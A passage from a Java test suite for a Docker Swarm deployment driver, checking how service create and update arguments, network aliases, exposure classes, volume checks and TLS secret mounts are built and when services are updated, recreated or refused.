    assertTrue(argv.stream().noneMatch(argument -> argument.contains("qits-gateway-certs")));
    // What only config states is kept.
    assertTrue(
        argv.containsAll(
            List.of(
                "--mount",
                "type=volume,source=qits-gateway-letsencrypt,target=/work/.letsencrypt")),
        argv.toString());
    // One publish per port and protocol; the declaration's target wins for 443.
    assertEquals(1, argv.stream().filter(argument -> argument.startsWith("published=8080,")).count());
    assertEquals(1, argv.stream().filter(argument -> argument.startsWith("published=443,")).count());
    assertTrue(argv.contains("published=443,target=8443,mode=host"), argv.toString());
    assertTrue(argv.contains("published=5353,target=53,protocol=udp,mode=host"), argv.toString());
    // One alias per name, the declaration's first, then what config adds.
    assertTrue(
        argv.contains("name=qits-net,alias=registry.dev.localhost,alias=dev-qits-platform-edge"),
        argv.toString());
    // One group per gid: config's 989 and the socket's own, the second only when it differs.
    assertEquals(1, occurrences(argv, "--group", "989"), argv.toString());
    assertEquals(1, occurrences(argv, "--group", gid), argv.toString());
    assertEquals("989".equals(gid) ? 1 : 2, flagCount(argv, "--group"), argv.toString());
  }

  @Test
  void qitsPortInADeclaredPublishIsTheConfiguredHostPort() {
    SwarmDeploymentDriver driver = driver();
    driver.scriptDockerSocket(Path.of("/nonexistent/docker.sock"));
    driver.qitsPort = 9080;

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), edgeShape()), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(
        argv.containsAll(List.of("--publish", "published=9080,target=8080,mode=host")),
        argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.contains("QITS_PORT")), argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.startsWith("published=8080,")));
  }

  @Test
  void aSubstitutedQitsPortIsDedupedAgainstTheSamePortInTheExtras() {
    // The edge's migration step with the placeholder in it: config still says publishes[0]=8080:8080
    // and the file says ${QITS_PORT}:8080. At the shipped 8080 they are one port and render once.
    SwarmDeploymentDriver driver =
        driver(Map.of(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8080:8080"));
    driver.scriptDockerSocket(Path.of("/nonexistent/docker.sock"));

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), edgeShape()), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(
        1, argv.stream().filter(argument -> argument.startsWith("published=8080,")).count(), argv.toString());
    assertTrue(argv.contains("published=8080,target=8080,mode=host"), argv.toString());
  }

  @Test
  void theSocketGroupIsDedupedAgainstTheGidConfigAlreadySends() throws IOException {
    SwarmDeploymentDriver probe = driver();
    String gid = fakeSocketGid(probe);
    SwarmDeploymentDriver driver =
        driver(Map.of(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.groups[0]", gid));
    fakeSocketGid(driver);

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), edgeShape()), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(1, flagCount(argv, "--group"), argv.toString());
    assertTrue(argv.containsAll(List.of("--group", gid)), argv.toString());
  }

  @Test
  void aSocketThatCannotBeReadAddsNoGroup() {
    SwarmDeploymentDriver driver = driver();
    driver.scriptDockerSocket(Path.of("/nonexistent/qits-test/docker.sock"));

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), edgeShape()), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(0, flagCount(argv, "--group"), argv.toString());
    assertTrue(argv.stream().anyMatch(argument -> argument.contains("type=bind")), argv.toString());
  }

  @Test
  void aBindOfAnythingButTheSocketEarnsNoGroup() throws IOException {
    SwarmDeploymentDriver driver = driver();
    fakeSocketGid(driver);
    DeclaredShape shape =
        new DeclaredShape(
            List.of(new ServiceExtras.Mount(ServiceExtras.MountKind.BIND, "/srv/a", "/a", false)),
            List.of(),
            List.of());

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), shape), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(0, flagCount(argv, "--group"), argv.toString());
  }

  @Test
  void aDeclaredPublishThatDemandsAnIpIsRefusedAsConfigsIs() {
    DeclaredShape shape =
        new DeclaredShape(List.of(), List.of("127.0.0.1:1:1"), List.of());

    assertThrows(
        ServiceExtras.Refused.class,
        () ->
            driver()
                .buildCreateArgv(withShape(spec(), shape), "dev-qits-gateway", List.of("qits-net")));
  }

  @Test
  void anUpdateRestatesNoneOfTheDeclaredShape() {
    // Exactly the extras' rule: a service keeps the mounts, ports and attachments it was created
    // with, and an update states the image, the identity, the policy and the environment.
    List<String> argv =
        driver().buildUpdateArgv(withShape(spec(), edgeShape()), "dev-qits-gateway");

    assertTrue(argv.stream().noneMatch(argument -> argument.equals("--mount")), argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.equals("--publish")), argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.equals("--group")), argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.startsWith("--network")), argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.contains("dev.localhost")), argv.toString());
  }

  @Test
  void aDeclaredAliasMissingFromTheLiveServiceRecreatesItWithTheEnvironmentPutIn() {
    SwarmDeploymentDriver driver = driver();
    driver.scriptDockerSocket(Path.of("/nonexistent/qits-test/docker.sock"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("TaskTemplate.Networks", result(0, "registry.dev.localhost\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(withShape(spec(), edgeShape()));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service update").isEmpty(), "an update could never carry the alias");
    assertEquals(List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
    assertTrue(
        cli.matching("service create")
            .contains(
                "name=qits-net,alias=registry.dev.localhost,alias=mirror.dev.localhost"
                    + ",alias=githost.dev.localhost,alias=githost.dev.internal"),
        cli.matching("service create").toString());
  }

  @Test
  void aServiceThatAlreadyAnswersToEveryDeclaredAliasIsAnOrdinaryUpdate() {
    // A declared bind or publish the live service lacks is NOT a reason to recreate — config's are
    // not either, and a recreate of the edge over a port is an outage nobody asked for. The alias
    // is the one arm that forces it, as config's alias does.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        "TaskTemplate.Networks",
        result(
            0,
            "registry.dev.localhost\nmirror.dev.localhost\ngithost.dev.localhost\n"
                + "githost.dev.internal\n"));
    cli.script("ContainerSpec.Mounts", result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(withShape(spec(), edgeShape()));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), cli.calls.toString());
    assertFalse(cli.matching("service update").isEmpty(), "the ordinary update path");
  }

  // --- renamed_from: the predecessor's wire address as a derived alias (qits-1399) -------------

  /** The same spec, from a repository that declares {@code renamed_from:}. */
  private static DeploymentDriver.ServiceSpec renamed(
      DeploymentDriver.ServiceSpec spec, String renamedFrom, boolean takesOverPredecessor) {
    return new DeploymentDriver.ServiceSpec(
        spec.environmentId(),
        spec.environmentName(),
        spec.applicationId(),
        spec.applicationName(),
        spec.deploymentId(),
        spec.commitSha(),
        spec.version(),
        spec.deploymentName(),
        spec.wireAlias(),
        spec.networks(),
        spec.imageRef(),
        spec.healthPath(),
        spec.healthCmd(),
        spec.availableOnEnv(),
        spec.updateOrder(),
        spec.publishMode(),
        spec.resources(),
        spec.volumes(),
        spec.stopGracePeriod(),
        spec.shape(),
        renamedFrom,
        takesOverPredecessor);
  }

  @Test
  void aRenamedServiceAnswersOnItsPredecessorsWireAddressToo() {
    // Derived from the spec, never from config: a dialer still holding `dev-qits-platform-gateway`
    // reaches the successor once the predecessor's service is gone.
    List<String> argv =
        driver()
            .buildCreateArgv(
                renamed(spec(), "qits-platform-gateway", false),
                "dev-qits-gateway",
                List.of("qits-net", "qits-env-dev"));

    assertEquals(
        List.of(
            "--network", "name=qits-net,alias=dev-qits-platform-gateway",
            "--network", "qits-env-dev"),
        networkArguments(argv),
        argv.toString());
  }

  @Test
  void theDerivedAliasFollowsWhatConfigDeclares() {
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                "registry.dev.localhost"));

    List<String> argv =
        driver.buildCreateArgv(
            renamed(spec(), "qits-platform-gateway", false), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(
        List.of("--network", "name=qits-net,alias=registry.dev.localhost,alias=dev-qits-platform-gateway"),
        networkArguments(argv),
        argv.toString());
  }

  @Test
  void noRenamedFromIsTheArgvItAlwaysWas() {
    List<String> plain =
        driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net", "qits-env-dev"));
    List<String> unrenamed =
        driver()
            .buildCreateArgv(
                renamed(spec(), null, false),
                "dev-qits-gateway",
                List.of("qits-net", "qits-env-dev"));

    assertEquals(plain, unrenamed);
    assertTrue(plain.stream().noneMatch(argument -> argument.contains("alias=")), plain.toString());
  }

  @Test
  void aSuccessorTakingOverAServingPredecessorIsRecreatedOnceForTheOldAddress() {
    // The one moment dialers of the old address exist: an existing successor without it is
    // recreated, exactly as a missing declared alias is.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("TaskTemplate.Networks", result(0, "registry.dev.localhost\n"));
    cli.script("service ps", result(0, ""));

    DeploymentDriver.ApplyResult applied =
        driver.apply(renamed(spec(), "qits-platform-gateway", true));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertFalse(cli.matching("service rm dev-qits-gateway").isEmpty(), cli.calls.toString());
    assertTrue(
        String.join(" ", cli.matching("service create"))
            .contains("alias=dev-qits-platform-gateway"),
        cli.calls.toString());
  }

  @Test
  void aSuccessorWhoseAliasIsLiveIsUpdatedInPlaceRatherThanRecreatedAgain() {
    // No loop: once the service answers to the old address, every later deployment is an update.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("TaskTemplate.Networks", result(0, "dev-qits-platform-gateway\n"));

    driver.apply(renamed(spec(), "qits-platform-gateway", true));

    assertTrue(cli.matching("service rm").isEmpty(), cli.calls.toString());
    assertFalse(cli.matching("service update").isEmpty());
  }

  @Test
  void aSuccessorOfAScaledDownShellIsNeverRecreatedForTheOldAddress() {
    // qits-edge's case: its predecessor is a SCALED_TO_ZERO shell, so the old address answers
    // nothing today and a recreate would take the ingress down for it. The alias rides the next
    // create instead, and this deployment is the ordinary update — not even an inspect is spent.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    // Every alias the edge declares is live; only the derived one is missing.
    cli.script(
        "TaskTemplate.Networks",
        result(
            0,
            "registry.dev.localhost\nmirror.dev.localhost\ngithost.dev.localhost\n"
                + "githost.dev.internal\n"));

    DeploymentDriver.ApplyResult applied =
        driver.apply(withShapeRenamed(edgeShape(), "qits-platform-gateway"));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), cli.calls.toString());
    assertFalse(cli.matching("service update").isEmpty(), "the ordinary update path");
  }

  private DeploymentDriver.ServiceSpec withShapeRenamed(DeclaredShape shape, String renamedFrom) {
    return renamed(withShape(spec(), shape), renamedFrom, false);
  }

  @Test
  void theDeployerRefusesToRenameItself() {
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("task-container-id");
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));
    cli.script("--format {{.ID}}", result(0, "svc123"));

    assertTrue(driver.isOwnService("dev-qits-gateway"));
    DeploymentDriver.ApplyResult applied =
        driver.apply(renamed(spec(), "qits-platform-gateway", false));

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertEquals(
        DeploymentDriver.selfRenameRefusal("qits-gateway", "qits-platform-gateway"),
        applied.detail());
    assertTrue(cli.matching("service update").isEmpty(), "nothing was issued");
    assertTrue(cli.matching("service rm").isEmpty());
  }

  @Test
  void publishesAreTheUnionOfTheDeclarationAndConfig() {
    assertFalse(driver().publishesPorts(spec()));
    assertTrue(driver().publishesPorts(withShape(spec(), edgeShape())));
    assertTrue(
        driver(Map.of(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8080:8080"))
            .publishesPorts(spec()));
  }

  @Test
  void aVolumeIsPresentOnlyWhenTheListNamesItOnALineOfItsOwn() {
    // qits-1772: a renamed application's private volume is resolved against what exists. The list
    // is filtered by an anchored name, but docker's filter is a pattern, so the exact line decides.
    SwarmDeploymentDriver driver = driver();
    cli.script("volume ls", result(0, "qits-edge-letsencrypt\n"));

    assertEquals(
        DeploymentDriver.VolumePresence.present(), driver.volumeExists("qits-edge-letsencrypt"));
    assertEquals(
        List.of("docker", "volume", "ls", "-q", "--filter", "name=^qits-edge-letsencrypt$"),
        cli.matching("volume ls"));

    cli.script("volume ls", result(0, "qits-edge-letsencrypt-old\n"));
    assertEquals(
        DeploymentDriver.VolumePresence.absent(), driver.volumeExists("qits-edge-letsencrypt"));
    cli.script("volume ls", result(0, ""));
    assertEquals(DeploymentDriver.VolumePresence.absent(), driver.volumeExists("qits-stt-data"));
  }

  @Test
  void aVolumeListThatFailsIsUnknownNeverAbsent() {
    SwarmDeploymentDriver driver = driver();
    cli.script("volume ls", result(1, "Cannot connect to the Docker daemon"));

    DeploymentDriver.VolumePresence presence = driver.volumeExists("qits-stt-data");

    assertEquals(DeploymentDriver.VolumeState.UNKNOWN, presence.state());
    assertTrue(presence.detail().contains("Cannot connect"), presence.detail());

    cli.script("volume ls", new ContainerProcess.Result(0, "", true, false));
    assertEquals(
        DeploymentDriver.VolumeState.UNKNOWN, driver.volumeExists("qits-stt-data").state());
  }

  @Test
  void aVolumeNameThatCouldNotBeMountedIsUnknownWithoutAskingTheRuntime() {
    SwarmDeploymentDriver driver = driver();

    assertEquals(
        DeploymentDriver.VolumeState.UNKNOWN, driver.volumeExists("bad,name=x").state());
    assertEquals(0, cli.count("volume ls"));
  }

  // --- exposure: the networks a service joins (qits-1976) --------------------------------------

  /** {@link #spec()} with an exposure class of its own. */
  private DeploymentDriver.ServiceSpec exposed(DeploymentDriver.Exposure exposure) {
    DeploymentDriver.ServiceSpec base = spec();
    return new DeploymentDriver.ServiceSpec(
        base.environmentId(),
        base.environmentName(),
        base.applicationId(),
        base.applicationName(),
        base.deploymentId(),
        base.commitSha(),
        base.version(),
        base.deploymentName(),
        base.wireAlias(),
        base.networks(),
        base.imageRef(),
        base.healthPath(),
        base.healthCmd(),
        base.availableOnEnv(),
        base.updateOrder(),
        base.publishMode(),
        base.resources(),
        base.volumes(),
        base.stopGracePeriod(),
        base.shape(),
        base.renamedFrom(),
        base.takesOverPredecessor(),
        exposure);
  }

  private SwarmDeploymentDriver driverWithAnAlias() {
    return driver(
        Map.of(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]", "registry.dev.localhost"));
  }

  @Test
  void aSpecThatNamesNoExposureIsPublicAndJoinsTheFlatNetworkAlone() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = spec();

    assertEquals(DeploymentDriver.Exposure.PUBLIC, spec.exposure(), "the default");
    assertEquals(List.of("qits-net"), driver.collapse(spec));
    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of("--network", "qits-net"), networkArguments(argv), "byte for byte as before");
  }

  @Test
  void aPublicServiceCarriesItsAliasesOnTheFlatNetwork() {
    SwarmDeploymentDriver driver = driverWithAnAlias();
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PUBLIC);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(
        List.of("--network", "name=qits-net,alias=registry.dev.localhost"), networkArguments(argv));
  }

  @Test
  void aPrivateServiceJoinsThePrivateOverlayAloneWithItsAliasesOnIt() {
    SwarmDeploymentDriver driver = driverWithAnAlias();
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    assertEquals(List.of("qits-private"), driver.collapse(spec));
    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(
        List.of("--network", "name=qits-private,alias=registry.dev.localhost"),
        networkArguments(argv),
        "never on qits-net, where the public edge could reach it");
  }

  @Test
  void aServiceSitsOnAtMostOneNetworkWhateverItsExposure() {
    // qits-2174: never two networks, so no bridge. `isolated` (qits-3523) is on none.
    SwarmDeploymentDriver driver = driverWithAnAlias();
    for (DeploymentDriver.Exposure exposure : DeploymentDriver.Exposure.values()) {
      int expected = exposure == DeploymentDriver.Exposure.ISOLATED ? 0 : 1;
      assertEquals(expected, driver.collapse(exposed(exposure)).size(), exposure.toString());
    }
    assertEquals(List.of("qits-net"), driver.collapse(exposed(DeploymentDriver.Exposure.PUBLIC)));
    assertEquals(
        List.of("qits-private"), driver.collapse(exposed(DeploymentDriver.Exposure.PRIVATE)));
  }


  @Test
  void anArgvThatWouldBridgeTheTwoNetworksIsRefused() {
    SwarmDeploymentDriver driver = driver();
    String refusal =
        "dev-qits-gateway would sit on qits-net and qits-private at once; refused (qits-2174)";

    assertEquals(
        refusal,
        driver.bridgeRefusal(
            "dev-qits-gateway",
            List.of("docker", "service", "create", "--network", "qits-net", "--network",
                "name=qits-private,alias=x", IMAGE)));
    assertEquals(
        refusal,
        driver.bridgeRefusal(
            "dev-qits-gateway",
            List.of("docker", "service", "update", "--network", "qits-net", "--network-add",
                "name=qits-private", "dev-qits-gateway")));
    // The self move adds one and removes the other in the same update: never bridged.
    assertNull(
        driver.bridgeRefusal(
            "dev-qits-gateway",
            List.of("docker", "service", "update", "--network-add", "name=qits-private",
                "--network-rm", "qits-net", "dev-qits-gateway")));
    assertNull(
        driver.bridgeRefusal(
            "dev-qits-gateway",
            List.of("docker", "service", "create", "--network", "qits-net", IMAGE)));
  }

  @Test
  void aBridgingDeploymentIsRefusedBeforeAnythingRuns() {
    // No spec can ask for it any more, so a driver whose collapse still answers two networks
    // stands in for whatever might: the refusal is the last line before the command, with no
    // break-glass.
    SwarmDeploymentDriver driver =
        configure(
            new SwarmDeploymentDriver() {
              @Override
              List<String> collapse(DeploymentDriver.ServiceSpec spec) {
                return List.of("qits-net", "qits-private");
              }
            },
            (application, environmentName) ->
                new SmallRyeConfigBuilder()
                    .withSources(new PropertiesConfigSource(Map.of(), "test", 100))
                    .build());
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertEquals(
        "dev-qits-gateway would sit on qits-net and qits-private at once; refused (qits-2174)",
        applied.detail());
    assertTrue(cli.matching("service create").isEmpty(), cli.calls.toString());
    assertTrue(cli.matching("service rm").isEmpty(), cli.calls.toString());
  }


  @Test
  void aliasesWithNoNetworkAtAllRefuseTheDeployment() {
    SwarmDeploymentDriver driver = driverWithAnAlias();

    assertThrows(
        ServiceExtras.Refused.class,
        () -> driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of()));
  }

  @Test
  void thePrivateOverlayIsCreatedEncryptedAttachableAndOnItsFixedSubnet() {
    List<String> argv =
        driver()
            .buildNetworkCreateArgv(
                new DeploymentDriver.Network(
                    "qits-private", null, DeploymentDriver.NetworkKind.BUNDLE, null));

    assertEquals(
        List.of(
            "docker", "network", "create", "-d", "overlay", "--attachable", "--opt", "encrypted",
            "--subnet", "10.231.0.0/20", "--label", "qits.platform.deployments.network=private",
            "qits-private"),
        argv);
  }

  @Test
  void theFlatNetworksCreateArgvIsUnchanged() {
    List<String> argv =
        driver()
            .buildNetworkCreateArgv(
                new DeploymentDriver.Network(
                    "qits-net", null, DeploymentDriver.NetworkKind.BUNDLE, null));

    assertEquals(
        List.of(
            "docker", "network", "create", "-d", "overlay", "--attachable", "--label",
            "qits.platform.deployments.network=bundle", "qits-net"),
        argv);
  }

  @Test
  void aPrivateDeploymentEnsuresThePrivateOverlayWhenItIsMissing() {
    SwarmDeploymentDriver driver = driver();
    cli.script("network inspect qits-private", result(1, "Error: No such network: qits-private"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    List<String> created = cli.matching("network create");
    assertTrue(created.contains("encrypted"), created.toString());
    assertEquals("qits-private", created.get(created.size() - 1));
    assertEquals(0, cli.count("network create -d overlay --attachable --label"), "no flat create");
  }

  /** A live service whose spec lists these network IDs, with qits-net and qits-private resolvable. */
  private void scriptLiveNetworks(String liveTargets) {
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("network inspect --format {{.ID}} qits-net", result(0, "flatnetid0000000000000001\n"));
    cli.script(
        "network inspect --format {{.ID}} qits-private", result(0, "privnetid0000000000000002\n"));
    cli.script(SwarmDeploymentDriver.SPEC_NETWORK_TARGETS_FORMAT, result(0, liveTargets));
  }

  @Test
  void aLiveServiceOnQitsNetThatDeclaresNoExposureIsUPDATEDANDNOTRECREATED() {
    // THIS IS THE TEST THAT PROTECTS THE ESTATE — do not delete it. No repository declares an
    // exposure, so every service is public, its collapse is exactly [qits-net], and its live spec
    // names qits-net by ID (the daemon stores IDs, not names). Read as names alone, the live list
    // would match nothing and every service on the platform would be recreated on its next
    // deployment.
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "nothing is recreated");
    assertFalse(cli.matching("service update").isEmpty(), "the ordinary update path");
    assertEquals(1, cli.count(SwarmDeploymentDriver.SPEC_NETWORK_TARGETS_FORMAT), "it was asked");
  }

  @Test
  void aLiveServiceWhoseSpecNamesTheNetworkByNameMatchesToo() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("qits-net\n");

    driver.apply(spec());

    assertTrue(cli.matching("service rm").isEmpty());
  }

  @Test
  void aLeftoverQitsPlatformAttachmentIsDriftAndLeftByARollingUpdate() {
    // qits-2174: drift reads every attachment, so the plane's leftover overlay is seen. The
    // placement network is there, so it is no recreate: the update leaves qits-platform in place,
    // under the service's own update order — a start-first edge leaves it with no outage.
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\nplatformnetid000000000003\n");
    cli.script(
        "network inspect --format {{.Name}} platformnetid000000000003",
        result(0, "qits-platform\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "not a recreate");
    List<String> update = cli.matching("service update");
    assertEquals(List.of("qits-platform"), dnsArguments(update, "--network-rm"), update.toString());
    assertTrue(update.containsAll(List.of("--update-order", "start-first")), update.toString());
    assertEquals(List.of(), dnsArguments(update, "--network-add"));
  }

  @Test
  void ingressIsNeverDrift() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\ningressnetid0000000000005\n");
    cli.script(
        "network inspect --format {{.Name}} ingressnetid0000000000005", result(0, "ingress\n"));

    driver.apply(spec());

    assertTrue(cli.matching("service rm").isEmpty());
    assertEquals(List.of(), dnsArguments(cli.matching("service update"), "--network-rm"));
    assertEquals(
        Optional.of(DeploymentDriver.Exposure.PUBLIC), driver.liveExposure("dev-qits-gateway"));
  }

  @Test
  void aNetworkWhoseNameCannotBeReadIsLeftAlone() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\nsomeothernetid00000000003\n");
    cli.script("network inspect --format {{.Name}} someothernetid", result(1, "Error: gone"));

    driver.apply(spec());

    assertTrue(cli.matching("service rm").isEmpty());
    assertEquals(List.of(), dnsArguments(cli.matching("service update"), "--network-rm"));
  }


  @Test
  void aServiceMovedToPrivateIsRemovedAndCreatedOnThePrivateOverlay() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertEquals(List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
    assertTrue(cli.matching("service update").isEmpty(), "an update could never move a network");
    List<String> created = cli.matching("service create");
    assertEquals(List.of("--network", "qits-private"), networkArguments(created));
  }

  @Test
  void aPublicServiceStillOnThePrivateOverlayLeavesItByARollingUpdateNotARecreate() {
    // Its placement network is there and an extra one is too (qits-2174): `--network-rm` for the
    // extra, in the ordinary update, rather than the remove-and-create a missing placement takes.
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\nprivnetid0000000000000002\n");

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "not a recreate");
    assertTrue(cli.matching("service create").isEmpty());
    assertEquals(
        List.of("qits-private"), dnsArguments(cli.matching("service update"), "--network-rm"));
  }



  // --- exposure: isolated (qits-3523) ----------------------------------------------------------

  /** qits-public's shape: isolated, a public name, `tls: wildcard`, handed a certificate. */
  private DeploymentDriver.ServiceSpec isolatedPublicHost() {
    return exposed(DeploymentDriver.Exposure.ISOLATED)
        .withResources(List.of(CERTIFICATE))
        .withAccess(
            new AccessShape(AccessShape.Ingress.UNSET, true, true, false, null)
                .withCertificateReload(AccessShape.CertificateReload.RESTART)
                .withServedHosts(List.of("public.qits.wohlben.eu")));
  }

  @Test
  void anIsolatedServiceIsCreatedOnNoNetwork() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = isolatedPublicHost();

    assertEquals(List.of(), driver.collapse(spec));
    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(List.of(), networkArguments(argv), argv.toString());
    List<String> labels = after(argv, "--label");
    assertTrue(labels.contains("qits.platform.deployments.exposure=isolated"), labels.toString());
    assertTrue(
        labels.stream().noneMatch(l -> l.startsWith(DeploymentDriver.PLACEMENT_LABEL)),
        labels.toString());
  }

  @Test
  void anIsolatedTlsServiceGetsItsCertificateAsSwarmSecrets() {
    // No network is needed: the secrets travel with the task, through the Docker API.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = isolatedPublicHost();

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(
        List.of(
            "source=qits-tls-4a1f-crt,target=qits-tls.crt,uid=0,gid=0,mode=0440",
            "source=qits-tls-4a1f-key,target=qits-tls.key,uid=0,gid=0,mode=0440"),
        afterEach(argv, "--secret"),
        argv.toString());
    assertTrue(
        after(argv, "--env")
            .containsAll(
                List.of(
                    "QITS_TLS_CERT_FILE=/run/secrets/qits-tls.crt",
                    "QITS_TLS_KEY_FILE=/run/secrets/qits-tls.key")),
        argv.toString());
  }

  @Test
  void anIsolatedSpecHoldsNoReferenceIntoThePlatform() {
    // A resolver is there to be handed out, and an isolated service still gets none.
    SwarmDeploymentDriver driver = dnsFirstDriver();
    scriptQitsDns("10.231.0.12");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec = isolatedPublicHost();

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertFalse(driver.wantsPrivateEdgeResolvers(spec));
    for (String flag : List.of("--dns", "--network", "--network-add", "--host")) {
      assertFalse(argv.contains(flag), flag + " in " + argv);
    }
    for (String entry : afterEach(argv, "--env")) {
      String key = entry.substring(0, entry.indexOf('='));
      String value = entry.substring(entry.indexOf('=') + 1);
      assertFalse(
          key.startsWith("QITS_RESOURCE_") && !key.equals("QITS_RESOURCE_CERTIFICATE_SERIAL"),
          "no resource but the certificate's serial: " + entry);
      assertFalse(key.contains("OTEL_EXPORTER") || key.contains("_URL"), "no endpoint: " + entry);
      for (String internal : List.of("http://", "tasks.", "qits-private", "qits-net", "10.231.")) {
        assertFalse(value.contains(internal), "no internal address: " + entry);
      }
    }
  }

  @Test
  void aServiceMovedFromPrivateToIsolatedLeavesItsNetworkByAStartFirstUpdate() {
    // qits-3523: no remove and create, so the published port is never without a task. Its old
    // placement label goes with the network.
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("privnetid0000000000000002\n");

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.ISOLATED));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "not a recreate");
    assertTrue(cli.matching("service create").isEmpty());
    List<String> update = cli.matching("service update");
